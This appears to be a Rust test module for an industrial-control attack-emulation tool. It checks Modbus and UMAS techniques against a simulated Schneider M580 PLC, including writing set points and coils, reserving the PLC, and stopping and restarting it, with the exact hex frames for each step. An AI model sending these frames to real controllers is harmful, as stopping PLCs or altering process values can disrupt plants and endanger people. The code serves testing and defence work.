            let log = std::env::temp_dir().join(format!("sb-ics-mb-dry-{n:08x}.log"));
            let mut c = TechniqueConfig::default();
            c.parameters.insert("log_file".into(), log.to_string_lossy().into_owned());
            let r = run(&ModbusProbe { op }, &c, true, never).await.unwrap();
            assert!(r.success && r.message.starts_with("DRY RUN: "), "{}", r.message);
            assert!(r.message.contains("sinkhole.signalbench.sigre.xyz:502"), "{}", r.message);
            assert!(r.artifacts.is_empty() && !log.exists());
        }
        let mut c = TechniqueConfig::default();
        c.parameters.insert("interval_ms".into(), "1900".into());
        let e = run(&ModbusProbe { op: ModbusOp::Monitor }, &c, true, never).await.unwrap_err();
        assert!(e.contains("interval_ms must be 100-1500"), "{e}");
    }

    /// A reply PDU for transaction `txn` (unit 1, or 0 for UMAS).
    fn reply(txn: u16, unit: u8, pdu: &str) -> Vec<u8> {
        adu(txn, unit, &h(pdu))
    }

    #[tokio::test]
    async fn identify_reads_the_m580s_names() {
        let read_id = "5a00fe 063001070000000060020000040006010701000000 00 0c424d45205035382032303430 \
                       0201010000000040000401000000007c02 0c424d58205033342032303230";
        let mut script = Script::new(vec![
            reply(0x2000, 1, "2b0e018100000300145363686e656964657220456c6563747269632020010c424d45205035382032303430020476322e37"),
            reply(0x2001, 1, "110e01ff424d45205035382032303430"),
            reply(0x2002, 0, "5a00fe fd030006000032000000000000"),
            reply(0x2003, 0, read_id),
        ]);
        let mut t = Transcript::default();
        let mut mb = Mb::new(&mut script, &mut t, Duration::from_secs(1), 0x2000);
        let o = identify(&mut mb).await.unwrap();
        assert_eq!(
            o.summary,
            "vendor 'Schneider Electric', product 'BME P58 2040', revision 'v2.7' (Read Device Identification, \
             conformity 0x81); Report Server ID: BME P58 2040; UMAS READ_ID: CPU 'BME P58 2040', \
             hardware id 06300107 (also names BMX P34 2020); max UMAS frame 1021"
        );
        let sent = script.sent.lock().unwrap().clone();
        assert_eq!(sent[0].1, h("200000000005012b0e0100"));
        assert_eq!(sent[3].1, h("200300000004005a0002"));
        assert!(sent.iter().all(|(k, _)| *k == Kind::Read));
    }

    #[tokio::test]
    async fn set_points_are_written_read_back_and_put_back() {
        let mut script = Script::new(vec![
            reply(0x1000, 1, "030a 0384 012c 1194 0001 0960"),
            reply(0x1001, 1, "06 0020 5342"),
            reply(0x1002, 1, "10 001e 0002"),
            reply(0x1003, 1, "030a 5342 4943 5342 0001 0960"),
            reply(0x1004, 1, "10 001e 0003"),
            reply(0x1005, 1, "030a 0384 012c 1194 0001 0960"),
        ]);
        let sent = script.sent.clone();
        let mut t = Transcript::default();
        let mut mb = Mb::new(&mut script, &mut t, Duration::from_secs(1), 0x1000);
        let o = modify_parameter(&mut mb).await.unwrap();
        assert!(!o.partial, "{}", o.summary);
        assert!(
            o.summary.starts_with(
                "set points %MW30-%MW34 0x0384 0x012c 0x1194 0x0001 0x0960: FC 06 %MW32 := 0x5342 ('SB') acknowledged, \
                 FC 10 %MW30-%MW31 := 0x5342 0x4943 ('SBIC') acknowledged, read back 0x5342 0x4943 0x5342 0x0001 \
                 0x0960; FC 10 %MW30-%MW32 := the originals acknowledged"
            ),
            "{}",
            o.summary
        );
        let sent = sent.lock().unwrap().clone();
        let w = Kind::Change(StateChange::Write);
        let kinds: Vec<Kind> = sent.iter().map(|(k, _)| *k).collect();
        assert_eq!(kinds, vec![Kind::Read, w, w, Kind::Read, w, Kind::Read]);
        assert_eq!(sent[4].1, adu(0x1004, 1, &write_registers(30, &[0x0384, 0x012c, 0x1194])));
    }

    #[tokio::test]
    async fn coils_are_commanded_read_back_and_put_back_or_said_not_to_be() {
        for (last, partial) in [("0102 0000", false), ("0102 ff01", true)] {
            let mut script = Script::new(vec![
                reply(0x10, 1, "0102 0000"),
                reply(0x11, 1, "05 0064 ff00"),
                reply(0x12, 1, "0f 0065 0008"),
                reply(0x13, 1, "0102 a700"),
                reply(0x14, 1, "0f 0064 0009"),
                reply(0x15, 1, last),
            ]);
            let mut t = Transcript::default();
            let mut mb = Mb::new(&mut script, &mut t, Duration::from_secs(1), 0x10);
            let o = unauthorized_message(&mut mb).await.unwrap();
            assert_eq!(o.partial, partial, "{}", o.summary);
            assert!(
                o.summary.contains("coils %M100-%M108 000000000: FC 05 %M100 := ON acknowledged, FC 0F %M101-%M108 := 0x53 ('S') acknowledged, read back 111001010"),
                "{}",
                o.summary
            );
            let sent = script.sent.lock().unwrap().clone();
            assert_eq!(sent[2].1, h("00120000000801 0f 0065 0008 01 53"));
            assert_eq!(sent[4].1, h("00140000000901 0f 0064 0009 02 0000"));
        }
    }

    /// Change Operating Mode against `replies` (transactions from 0x50):
    /// the outcome (or error), the kinds and the frames sent.
    async fn change(replies: Vec<Vec<u8>>) -> (Result<Outcome, String>, Vec<Kind>, Vec<Vec<u8>>) {
        let mut script = Script::new(replies);
        let sent = script.sent.clone();
        let mut t = Transcript::default();
        let mut mb = Mb::new(&mut script, &mut t, Duration::from_secs(1), 0x50);
        let o = change_mode(&mut mb).await;
        let sent = sent.lock().unwrap().clone();
        (o, sent.iter().map(|(k, _)| *k).collect(), sent.into_iter().map(|(_, b)| b).collect())
    }

    /// INIT_COMM, the reservation (key 0x5c) and READ_PLC_INFO: 0x50-0x52.
    fn reserved_replies() -> Vec<Vec<u8>> {
        vec![
            reply(0x50, 0, "5a00fe fd03"),
            reply(0x51, 0, "5a00fe 5c"),
            reply(0x52, 0, "5a5cfe 008e0000 42fee10b 55bbfd29"),
        ]
    }

    fn mw0(txn: u16, value: u16) -> Vec<u8> {
        reply(txn, 1, &format!("0302 {value:04x}"))
    }

    const R: Kind = Kind::Read;
    const RESERVE: Kind = Kind::Change(StateChange::Reserve);

    #[tokio::test]
    async fn a_running_plc_is_stopped_started_and_released() {
        let mut replies = reserved_replies();
        replies.extend([mw0(0x53, 1), mw0(0x54, 2), mw0(0x55, 3), reply(0x56, 0, "5a5cfe"), reply(0x57, 0, "5a5cfe")]);
        replies.extend([mw0(0x58, 3), mw0(0x59, 3), mw0(0x5a, 3), reply(0x5b, 0, "5a5cfe"), reply(0x5c, 0, "5a5cfe")]);
        replies.extend([mw0(0x5d, 4), mw0(0x5e, 5), mw0(0x5f, 6), reply(0x60, 0, "5a5cfe")]);
        let (o, kinds, sent) = change(replies).await;
        let o = o.unwrap();
        assert!(!o.partial, "{}", o.summary);
        assert_eq!(
            o.summary,
            "reserved as SIGNALBENCH (key 0x5c; READ_PLC_INFO status 0x8e (reserved), CRCs 42fee10b 55bbfd29); %MW0 \
             1, 2, 3 over 1.2 s: moving (the program is scanning: RUN) -> UMAS STOP_PLC acknowledged -> %MW0 3, 3, 3 \
             over 1.2 s: still (the program is not scanning: STOP) -> UMAS START_PLC acknowledged -> %MW0 4, 5, 6 \
             over 1.2 s: moving (the program is scanning: RUN); reservation released"
        );
        let (stop, start) = (Kind::Change(StateChange::Stop), Kind::Change(StateChange::Start));
        assert_eq!(kinds, vec![R, RESERVE, R, R, R, R, R, stop, R, R, R, R, start, R, R, R, RESERVE]);
        // Unity's order: INIT_COMM, the reservation, KEEP_ALIVE while it is held.
        assert_eq!(sent[0], h("005000000005005a0001 00"));
        assert_eq!(sent[1], adu(0x51, 0, &umas(0, 0x10, &reserve_data(*b"SB", STATION))));
        assert_eq!(sent[6], h("005600000004005a5c12"));
        assert_eq!(sent[7], h("005700000006005a5c41ff00"));
        assert_eq!(sent[12], h("005c00000006005a5c40ff00"));
        assert_eq!(sent[16], h("006000000004005a5c11"));
    }

    #[tokio::test]
    async fn a_plc_not_seen_running_is_not_started_only_released() {
        let mut replies = reserved_replies();
        replies.extend([mw0(0x53, 5), mw0(0x54, 5), mw0(0x55, 5), reply(0x56, 0, "5a5cfe")]);
        let (o, kinds, _) = change(replies).await;
        let o = o.unwrap();
        assert!(!o.partial, "{}", o.summary);
        assert!(
            o.summary.ends_with(
                "%MW0 5, 5, 5 over 1.2 s: still (the program is not scanning: STOP): the PLC is not seen running, so \
                 nothing was changed; reservation released"
            ),
            "{}",
            o.summary
        );
        assert_eq!(kinds, vec![R, RESERVE, R, R, R, R, RESERVE]);
    }

    #[tokio::test]
    async fn a_stop_whose_answer_is_lost_is_started_all_the_same() {
        // STOP_PLC's answer comes late, with the next read's: skipped.
        let mut replies = reserved_replies();
        replies.extend([mw0(0x53, 1), mw0(0x54, 2), mw0(0x55, 3), reply(0x56, 0, "5a5cfe"), vec![]]);
        replies.extend([[reply(0x57, 0, "5a5cfe"), mw0(0x58, 3)].concat(), mw0(0x59, 3), mw0(0x5a, 3)]);
        replies.extend([reply(0x5b, 0, "5a5cfe"), reply(0x5c, 0, "5a5cfe"), mw0(0x5d, 4), mw0(0x5e, 5), mw0(0x5f, 6)]);
        replies.push(reply(0x60, 0, "5a5cfe"));
        let (o, kinds, _) = change(replies).await;
        let o = o.unwrap();
        assert!(o.partial, "{}", o.summary);
        assert!(o.summary.contains("-> UMAS STOP_PLC (its answer lost: UMAS STOP_PLC: ICS read timed out) -> %MW0 3, 3, 3"), "{}", o.summary);
        assert!(
            o.summary.ends_with("-- the PLC is running, though STOP_PLC's own answer was lost; reservation released"),
            "{}",
            o.summary
        );
        assert!(kinds.contains(&Kind::Change(StateChange::Start)) && kinds.last() == Some(&RESERVE));
    }

    #[tokio::test]
    async fn the_reservation_is_released_when_a_step_after_it_fails() {
        // READ_PLC_INFO answered for another transaction, %MW0 never answered.
        let replies = vec![
            reply(0x50, 0, "5a00fe fd03"),
            reply(0x51, 0, "5a00fe 5c"),
            reply(0x99, 0, "5a5cfe 008e0000 42fee10b 55bbfd29"),
            vec![],
            reply(0x54, 0, "5a5cfe"),
        ];
        let (o, kinds, sent) = change(replies).await;
        let o = o.unwrap();
        assert!(!o.partial, "{}", o.summary);
        assert!(o.summary.contains("READ_PLC_INFO not read (UMAS READ_PLC_INFO: a reply for transaction 0x0099 unit 0, not 0x0052 unit 0)"), "{}", o.summary);
        assert!(o.summary.ends_with("): nothing was changed; reservation released"), "{}", o.summary);
        assert_eq!(kinds, vec![R, RESERVE, R, R, RESERVE]);
        assert_eq!(sent[4], h("005400000004005a5c11"));
        // A release refused is [PARTIAL]: the lock may still be held.
        let mut replies = reserved_replies();
        replies.extend([mw0(0x53, 5), mw0(0x54, 5), mw0(0x55, 5), reply(0x56, 0, "5a5cfd01")]);
        let (o, _, _) = change(replies).await;
        let o = o.unwrap();
        assert!(o.partial && o.summary.ends_with("RELEASE_PLC_RESERVATION refused (5A FD 01) -- the reservation NOT released"), "{}", o.summary);
        // The reservation's own answer lost: an error after a Reserve went
        // out (the executor reports it [PARTIAL]: see wire.rs).
        let (o, kinds, _) = change(vec![reply(0x50, 0, "5a00fe fd03")]).await;
        assert!(o.unwrap_err().contains("UMAS TAKE_PLC_RESERVATION as SIGNALBENCH: ICS read timed out"));
        assert_eq!(kinds, vec![R, RESERVE]);
    }

    #[tokio::test]
    async fn a_write_whose_answer_is_lost_is_put_back_all_the_same() {
        let mut script = Script::new(vec![
            reply(0x1000, 1, "030a 0384 012c 1194 0001 0960"),
            vec![],
            [reply(0x1001, 1, "06 0020 5342"), reply(0x1002, 1, "10 001e 0002")].concat(),
            reply(0x1003, 1, "030a 5342 4943 5342 0001 0960"),
            reply(0x1004, 1, "10 001e 0003"),
            reply(0x1005, 1, "030a 0384 012c 1194 0001 0960"),
        ]);
        let mut t = Transcript::default();
        let mut mb = Mb::new(&mut script, &mut t, Duration::from_secs(1), 0x1000);
        let o = modify_parameter(&mut mb).await.unwrap();
        assert!(o.partial, "{}", o.summary);
        assert!(o.summary.contains("FC 06 %MW32 := 0x5342 ('SB') sent, its answer lost (FC 06 write %MW32 := 0x5342: ICS read timed out)"), "{}", o.summary);
        assert!(o.summary.ends_with("-- the set points put back, though the change's own answer was lost"), "{}", o.summary);
        assert!(t.lines().iter().any(|l| l.contains("a late reply to transaction 0x1001, skipped")));
        let sent = script.sent.lock().unwrap().clone();
        assert_eq!(sent[4].1, adu(0x1004, 1, &write_registers(30, &[0x0384, 0x012c, 0x1194])));
        // A coil write whose answer is lost: the originals written back too.
        let mut script = Script::new(vec![
            reply(0x10, 1, "0102 0000"),
            vec![],
            [reply(0x11, 1, "05 0064 ff00"), reply(0x12, 1, "0f 0065 0008")].concat(),
            reply(0x13, 1, "0102 a700"),
            reply(0x14, 1, "0f 0064 0009"),
            reply(0x15, 1, "0102 0000"),
        ]);
        let mut t = Transcript::default();
        let mut mb = Mb::new(&mut script, &mut t, Duration::from_secs(1), 0x10);
        let o = unauthorized_message(&mut mb).await.unwrap();
        assert!(o.partial && o.summary.ends_with("-- the coils put back, though the change's own answer was lost"), "{}", o.summary);
        let sent = script.sent.lock().unwrap().clone();
        assert_eq!(sent[4].1, h("00140000000901 0f 0064 0009 02 0000"));
    }

    #[tokio::test]
    async fn a_write_answered_acknowledge_for_later_is_put_back_all_the_same() {
        // Exception 05 (Acknowledge): the device took the write, to do later.
        let mut script = Script::new(vec![
            reply(0x1000, 1, "030a 0384 012c 1194 0001 0960"),
            reply(0x1001, 1, "86 05"),
            reply(0x1002, 1, "10 001e 0002"),
            reply(0x1003, 1, "030a 5342 4943 5342 0001 0960"),
            reply(0x1004, 1, "10 001e 0003"),
            reply(0x1005, 1, "030a 0384 012c 1194 0001 0960"),
        ]);
        let mut t = Transcript::default();
        let mut mb = Mb::new(&mut script, &mut t, Duration::from_secs(1), 0x1000);
        let o = modify_parameter(&mut mb).await.unwrap();
        assert!(o.partial, "{}", o.summary);
        assert!(o.summary.contains("FC 06 %MW32 := 0x5342 ('SB') sent, its answer lost (an FC 06 reply of exception 05 (Acknowledge): the write taken, to be carried out later)"), "{}", o.summary);
        assert!(o.summary.ends_with("-- the set points put back, though the change's own answer was lost"), "{}", o.summary);
        let sent = script.sent.lock().unwrap().clone();
        assert_eq!(sent[4].1, adu(0x1004, 1, &write_registers(30, &[0x0384, 0x012c, 0x1194])));
        // The same for a coil.
        let mut script = Script::new(vec![
            reply(0x10, 1, "0102 0000"),
            reply(0x11, 1, "85 05"),
            reply(0x12, 1, "0f 0065 0008"),
            reply(0x13, 1, "0102 a700"),
            reply(0x14, 1, "0f 0064 0009"),
            reply(0x15, 1, "0102 0000"),
        ]);
        let mut t = Transcript::default();
        let mut mb = Mb::new(&mut script, &mut t, Duration::from_secs(1), 0x10);
        let o = unauthorized_message(&mut mb).await.unwrap();
        assert!(o.partial && o.summary.ends_with("-- the coils put back, though the change's own answer was lost"), "{}", o.summary);
        let sent = script.sent.lock().unwrap().clone();
        assert_eq!(sent[4].1, h("00140000000901 0f 0064 0009 02 0000"));
    }

    #[tokio::test]
    async fn a_reply_for_another_transaction_or_unit_is_an_error() {
        for bad in [reply(0x31, 1, "0302 0000"), reply(0x30, 2, "0302 0000"), h("0030 0001 0004 01 0302"), h("0030 0000 ffff 01")] {
            let mut script = Script::new(vec![bad]);
            let mut t = Transcript::default();
            let mut mb = Mb::new(&mut script, &mut t, Duration::from_secs(1), 0x30);
            assert!(mb.words(0x03, 0, 1).await.is_err());
        }
        // An exception is an answer, not an error.
        let mut script = Script::new(vec![reply(0x40, 1, "8302")]);
        let mut t = Transcript::default();
        let mut mb = Mb::new(&mut script, &mut t, Duration::from_secs(1), 0x40);
        assert_eq!(mb.words(0x03, 1024, 1).await.unwrap(), Err(0x02));
    }
}
